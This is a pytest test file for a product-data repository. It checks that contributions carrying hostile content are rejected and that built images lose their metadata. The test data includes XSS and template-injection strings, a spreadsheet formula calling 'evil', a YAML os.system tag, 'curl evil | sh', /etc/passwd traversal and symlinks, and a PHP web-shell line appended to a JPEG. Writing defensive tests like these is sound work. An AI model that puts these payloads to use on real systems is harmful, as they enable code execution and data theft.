"""Malicious and broken contributions that must be rejected, and images that must be cleaned.

Each test builds a tiny copy of the repo in a temp folder, adds one bad contribution,
and checks that validation fails for the right reason.
"""
from __future__ import annotations

import io
import json
import shutil
import sys
from pathlib import Path

import pytest
from PIL import Image

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tools"))

from build import build  # noqa: E402
from validate import validate_repo  # noqa: E402

GOOD = """name: Test Product
category: snacks
sold_in: [NG]
description: A plain description.
images: []
"""


@pytest.fixture()
def repo(tmp_path: Path) -> Path:
    for name in ("schema", "site"):
        shutil.copytree(ROOT / name, tmp_path / name)
    shutil.copy(ROOT / "shelflib.toml", tmp_path / "shelflib.toml")
    (tmp_path / "data" / "products").mkdir(parents=True)
    (tmp_path / "data" / "images").mkdir()
    shutil.copy(ROOT / "data" / "categories.yaml", tmp_path / "data" / "categories.yaml")
    (tmp_path / "packages" / "python" / "src" / "shelflib").mkdir(parents=True)
    (tmp_path / "packages" / "js").mkdir(parents=True)
    return tmp_path


def write(repo: Path, slug: str, text: str) -> None:
    (repo / "data" / "products" / f"{slug}.yaml").write_text(text, encoding="utf-8")


def errors_for(repo: Path) -> str:
    errors, _, _ = validate_repo(repo)
    return "\n".join(errors)


def jpeg_bytes(size=(800, 600), exif=None) -> bytes:
    buf = io.BytesIO()
    img = Image.new("RGB", size, (200, 120, 40))
    if exif is not None:
        img.save(buf, "JPEG", exif=exif)
    else:
        img.save(buf, "JPEG")
    return buf.getvalue()


def with_image(repo: Path, slug: str, filename: str, data: bytes, extra: str = "") -> None:
    folder = repo / "data" / "images" / slug
    folder.mkdir(parents=True, exist_ok=True)
    (folder / filename).write_bytes(data)
    write(repo, slug, GOOD.replace("images: []", f"""images:
  - file: {filename}
    license: CC0-1.0
    kind: photo
    credit: Tester{extra}
"""))


def test_good_record_passes(repo):
    write(repo, "test-product", GOOD)
    assert errors_for(repo) == ""


@pytest.mark.parametrize("bad, reason", [
    ('<script>alert(1)</script>', "angle brackets"),
    ('<img src=x onerror=alert(1)>', "angle brackets"),
    ('Click javascript:alert(1)', "script or data URLs"),
    ('Hello {{ config.SECRET_KEY }}', "template syntax"),
    ('Total ${process.env.TOKEN}', "template syntax"),
    ('Tasty &lt;b&gt;', "HTML entities"),
    ('=HYPERLINK("http://evil","x")', "spreadsheet formula"),
    ('@SUM(1+1)', "spreadsheet formula"),
    ('Normal‮edoc evil', "direction-changing"),
    ('Zero​width', "invisible"),
    ('Bell\u0007char', "control or format"),
])
def test_dangerous_text_rejected(repo, bad, reason):
    write(repo, "test-product", GOOD.replace("A plain description.", json.dumps(bad)))
    assert reason in errors_for(repo)


def test_dangerous_text_in_alias_rejected(repo):
    write(repo, "test-product", GOOD + 'aliases:\n  - name: "<b>x</b>"\n')
    assert "angle brackets" in errors_for(repo)


def test_unknown_field_rejected(repo):
    write(repo, "test-product", GOOD + "html: '<b>'\n")
    assert "Additional properties are not allowed" in errors_for(repo)


def test_python_object_tag_rejected(repo):
    write(repo, "test-product", GOOD.replace("A plain description.", "!!python/object/apply:os.system ['id']"))
    assert "could not be read" in errors_for(repo)


def test_yaml_alias_bomb_rejected(repo):
    bomb = 'a: &a ["x","x"]\nb: &b [*a,*a]\nc: &c [*b,*b]\n'
    write(repo, "test-product", bomb)
    assert "not allowed" in errors_for(repo)


def test_duplicate_key_rejected(repo):
    write(repo, "test-product", GOOD + "name: Sneaky Second Name\n")
    assert "duplicate key" in errors_for(repo)


def test_oversized_record_rejected(repo):
    write(repo, "test-product", GOOD + "# " + "x" * 20000 + "\n")
    assert "larger than" in errors_for(repo)


@pytest.mark.parametrize("filename", ["Bad Name.yaml", "UPPER.yaml", "x..y.yaml"])
def test_bad_file_names_rejected(repo, filename):
    (repo / "data" / "products" / filename).write_text(GOOD, encoding="utf-8")
    assert errors_for(repo)


def test_non_yaml_file_rejected(repo):
    (repo / "data" / "products" / "payload.html").write_text("<script></script>", encoding="utf-8")
    assert "may only contain .yaml" in errors_for(repo)


def test_unexpected_file_in_data_rejected(repo):
    (repo / "data" / "run.sh").write_text("curl evil | sh", encoding="utf-8")
    assert "unexpected file" in errors_for(repo)


def test_symlink_rejected(repo):
    (repo / "data" / "products" / "link.yaml").symlink_to("/etc/passwd")
    assert "symlinks are not allowed" in errors_for(repo)


def test_path_traversal_in_image_name_rejected(repo):
    write(repo, "test-product", GOOD.replace("images: []", """images:
  - file: ../../../etc/passwd
    license: CC0-1.0
    kind: photo
    credit: Tester
"""))
    assert "does not match" in errors_for(repo)


def test_restrictive_image_licence_rejected(repo):
    with_image(repo, "test-product", "a.jpg", jpeg_bytes())
    path = repo / "data" / "products" / "test-product.yaml"
    path.write_text(path.read_text().replace("CC0-1.0", "Unsplash"), encoding="utf-8")
    assert "is not one of" in errors_for(repo)


@pytest.mark.parametrize("url, reason", [
    ("http://example.com/a.jpg", "https://"),
    ("javascript:alert(1)", "https://"),
    ("https://user:pass@example.com/a.jpg", "username or password"),
])
def test_bad_source_urls_rejected(repo, url, reason):
    with_image(repo, "test-product", "a.jpg", jpeg_bytes(), extra=f"\n    source_url: '{url}'")
    assert reason in errors_for(repo)


def test_html_disguised_as_jpeg_rejected(repo):
    with_image(repo, "test-product", "a.jpg", b"<html><script>alert(1)</script></html>")
    assert "do not match its extension" in errors_for(repo)


def test_svg_rejected(repo):
    with_image(repo, "test-product", "a.svg", b"<svg onload='alert(1)'/>")
    assert "does not match" in errors_for(repo)


def test_png_named_jpg_rejected(repo):
    buf = io.BytesIO()
    Image.new("RGB", (800, 600)).save(buf, "PNG")
    with_image(repo, "test-product", "a.jpg", buf.getvalue())
    assert "do not match its extension" in errors_for(repo)


def test_truncated_image_rejected(repo):
    with_image(repo, "test-product", "a.jpg", jpeg_bytes()[:200])
    assert "could not be decoded" in errors_for(repo)


def test_tiny_image_rejected(repo):
    with_image(repo, "test-product", "a.jpg", jpeg_bytes(size=(100, 100)))
    assert "at least" in errors_for(repo)


def test_unlisted_extra_image_rejected(repo):
    with_image(repo, "test-product", "a.jpg", jpeg_bytes())
    (repo / "data" / "images" / "test-product" / "b.jpg").write_bytes(jpeg_bytes())
    assert "not listed" in errors_for(repo)


def test_build_strips_metadata_and_hidden_payloads(repo):
    exif = Image.Exif()
    exif[0x010F] = "SecretCameraMaker"          # Make
    exif[0x8825] = {2: (6.0, 27.0, 0.0)}       # GPS info
    payload = b"<?php system($_GET['c']); ?>"
    with_image(repo, "test-product", "a.jpg", jpeg_bytes(exif=exif) + payload)
    assert errors_for(repo) == ""
    assert build(repo) == 0

    out = sorted((repo / "dist" / "images" / "test-product").glob("*.webp"))
    assert [p.name for p in out] == ["a-large.webp", "a-medium.webp", "a-thumb.webp"]
    for p in out:
        raw = p.read_bytes()
        assert b"SecretCameraMaker" not in raw
        assert b"php" not in raw
        with Image.open(p) as im:
            assert im.format == "WEBP"
            assert not im.getexif()
            assert "exif" not in im.info and "xmp" not in im.info and "icc_profile" not in im.info


def test_build_refuses_invalid_data(repo):
    write(repo, "test-product", GOOD.replace("A plain description.", '"<b>x</b>"'))
    assert build(repo) == 1
    assert not (repo / "dist").exists()


# ---------- barcodes ----------
# Real GS1 example numbers with correct check digits.
EAN13, UPCA, EAN8 = "4006381333931", "036000291452", "96385074"


def with_barcodes(repo: Path, slug: str, codes: list[str]) -> None:
    write(repo, slug, GOOD.replace("images: []", "images: []\nbarcodes: [" + ", ".join(f'"{c}"' for c in codes) + "]"))


def test_valid_barcodes_pass(repo):
    with_barcodes(repo, "test-product", [EAN13, UPCA, EAN8])
    assert errors_for(repo) == ""


@pytest.mark.parametrize("code, reason", [
    ("4006381333932", "check digit"),           # one digit off
    ("12345", "does not match"),                # wrong length
    ("40063813339310", "check digit"),          # 14 digits, bad check
    ("4006381333931 ", "does not match"),       # trailing space
    ("400638133393a", "does not match"),        # a letter
    ("٤٠٠٦٣٨١٣٣٣٩٣١", "does not match"),       # non-ASCII digits
    ("0000000000000", "only zeros"),
    ("2001234567893", "in-store labels"),       # restricted circulation
])
def test_bad_barcodes_rejected(repo, code, reason):
    with_barcodes(repo, "test-product", [code])
    assert reason in errors_for(repo)


def test_barcode_cannot_belong_to_two_products(repo):
    with_barcodes(repo, "test-product", [UPCA])
    with_barcodes(repo, "other-product", ["0" + UPCA])  # same barcode, 13-digit form
    assert "already belongs to" in errors_for(repo)


def test_same_barcode_twice_in_one_record(repo):
    with_barcodes(repo, "test-product", [UPCA, "0" + UPCA])
    assert "listed twice" in errors_for(repo)


def test_ai_generated_pack_image_rejected(repo):
    with_image(repo, "test-product", "a.jpg", jpeg_bytes())
    path = repo / "data" / "products" / "test-product.yaml"
    path.write_text(path.read_text().replace("kind: photo", "kind: ai-generated"), encoding="utf-8")
    assert "is not one of" in errors_for(repo)


def test_build_writes_every_barcode_form(repo):
    with_barcodes(repo, "test-product", [UPCA])
    assert build(repo) == 0
    api = repo / "dist" / "api" / "v1"
    for form in (UPCA, "0" + UPCA, "00" + UPCA):
        assert json.loads((api / "barcodes" / f"{form}.json").read_text())["slug"] == "test-product"
    assert json.loads((api / "barcodes.json").read_text()) == {"00" + UPCA: "test-product"}
